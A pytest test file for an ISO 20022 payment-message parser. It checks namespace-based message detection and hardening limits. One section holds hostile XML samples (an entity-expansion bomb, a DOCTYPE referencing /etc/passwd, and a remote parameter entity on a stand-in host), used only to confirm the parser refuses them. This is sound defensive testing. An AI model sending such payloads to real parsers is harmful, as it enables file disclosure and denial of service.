import pytest

from tystio.packs.iso20022 import _xml
from tystio.packs.iso20022.message import kind
from tystio.packs.iso20022.message.kind import Kind, MessageType

XML = "^packs/iso20022/_xml.py: data: "
KIND = "^packs/iso20022/message/kind.py: data: "
NAMESPACE = "urn:iso:std:iso:20022:tech:xsd:"


def document(version: str, body: str = "<GrpHdr/>") -> str:
    return f'<Document xmlns="{NAMESPACE}{version}">{body}</Document>'


@pytest.mark.parametrize(
    ("version", "found"),
    [
        ("pain.001.001.03", Kind.INITIATION),
        ("pain.001.001.09", Kind.INITIATION),
        ("pacs.008.001.02", Kind.TRANSFER),
        ("camt.053.001.02", Kind.STATEMENT),
        ("camt.053.001.08", Kind.STATEMENT),
        ("pain.002.001.10", Kind.STATUS),
    ],
)
def test_the_message_kind_and_version_come_from_the_namespace(version: str, found: Kind) -> None:
    detected = kind.parse(document(version))
    assert detected == MessageType(found, version)
    assert detected.namespace == NAMESPACE + version


def test_every_kind_lists_its_versions_and_root_element() -> None:
    assert set(kind.VERSIONS) == set(kind.ROOTS) == set(Kind)
    assert kind.VERSIONS[Kind.INITIATION][-1] == "pain.001.001.11"


@pytest.mark.parametrize(
    ("data", "error"),
    [
        (document("pain.001.001.02"), "pain.001.001.02 is not a supported message; supported: "),
        (document("camt.054.001.08"), "camt.054.001.08 is not a supported message"),
        (document("pain.001"), "'urn:iso:std:iso:20022:tech:xsd:pain.001' is not an ISO 20022"),
        ('<Document xmlns="urn:example:pain.001.001.09"/>', "'urn:example:pain.001.001.09' is"),
        ("<Document/>", "'' is not an ISO 20022 message namespace"),
        (f'<AppHdr xmlns="{NAMESPACE}pain.001.001.09"/>', "the root element must be Document"),
    ],
)
def test_unknown_messages_and_versions_are_refused_clearly(data: str, error: str) -> None:
    with pytest.raises(ValueError, match=KIND + error):
        kind.parse(data)


LAUGHS = """<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<Document xmlns="urn:iso:std:iso:20022:tech:xsd:pain.001.001.09">&lol3;</Document>"""

EXTERNAL = """<?xml version="1.0"?>
<!DOCTYPE Document SYSTEM "file:///etc/passwd">
<Document xmlns="urn:iso:std:iso:20022:tech:xsd:pain.001.001.09"/>"""

PARAMETER = """<!DOCTYPE d [<!ENTITY % remote SYSTEM "http://example.invalid/x.dtd"> %remote;]>
<Document/>"""


@pytest.mark.parametrize("data", [LAUGHS, EXTERNAL, PARAMETER])
def test_doctype_and_entity_declarations_are_refused(data: str) -> None:
    with pytest.raises(ValueError, match=XML + "DOCTYPE and ENTITY declarations are refused"):
        kind.parse(data)


def test_an_undeclared_entity_is_malformed() -> None:
    with pytest.raises(ValueError, match=XML + r"malformed XML \(undefined entity"):
        kind.parse(document("pain.001.001.09", "<GrpHdr>&secret;</GrpHdr>"))


def test_deep_nesting_is_refused_before_the_tree_is_built() -> None:
    depth = 10_000
    nested = "<a>" * depth + "</a>" * depth
    with pytest.raises(ValueError, match=XML + "XML nested more than 32 deep"):
        kind.parse(document("pain.001.001.09", nested))


def test_a_message_of_the_greatest_depth_is_read() -> None:
    inner = "<a>" * (_xml.MAX_DEPTH - 1) + "</a>" * (_xml.MAX_DEPTH - 1)
    assert kind.parse(document("pain.001.001.09", inner)).version == "pain.001.001.09"


def test_oversize_input_is_refused_before_parsing() -> None:
    padding = " " * _xml.MAX_BYTES
    with pytest.raises(ValueError, match=XML + "larger than 16777216 bytes"):
        kind.parse(document("pain.001.001.09") + padding)


def test_element_and_attribute_counts_are_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(_xml, "MAX_ELEMENTS", 5)
    with pytest.raises(ValueError, match=XML + "more than 5 XML elements"):
        kind.parse(document("pain.001.001.09", "<a/>" * 5))
    monkeypatch.setattr(_xml, "MAX_ELEMENTS", 100)
    monkeypatch.setattr(_xml, "MAX_ATTRIBUTES", 3)
    with pytest.raises(ValueError, match=XML + "more than 3 XML attributes"):
        kind.parse(document("pain.001.001.09", '<a x="1" y="2"/><a z="3" w="4"/>'))


@pytest.mark.parametrize(
    ("data", "error"),
    [
        (b"", "must be non-empty XML bytes or text"),
        (None, "must be non-empty XML bytes or text"),
        ("<Document>\udc80</Document>", "XML must be UTF-8$"),
        (b"<Document>\xff</Document>", "XML must be UTF-8$"),
        (b"<Document>\x00</Document>", "XML must be UTF-8 without NUL characters"),
        ("<Document>", r"malformed XML \(no element found"),
    ],
)
def test_input_that_is_not_utf8_xml_is_refused(data: object, error: str) -> None:
    with pytest.raises(ValueError, match=XML + error):
        kind.parse(data)  # type: ignore[arg-type]


def test_bytes_text_and_prefixed_namespaces_are_read_alike() -> None:
    prefixed = (
        f'<p:Document xmlns:p="{NAMESPACE}pacs.008.001.10" '
        'xmlns:x="urn:example" x:note="n"><p:GrpHdr/></p:Document>'
    )
    expected = MessageType(Kind.TRANSFER, "pacs.008.001.10")
    assert kind.parse(prefixed) == kind.parse(prefixed.encode()) == expected
    assert kind.parse(b"\xef\xbb\xbf" + prefixed.encode()) == expected
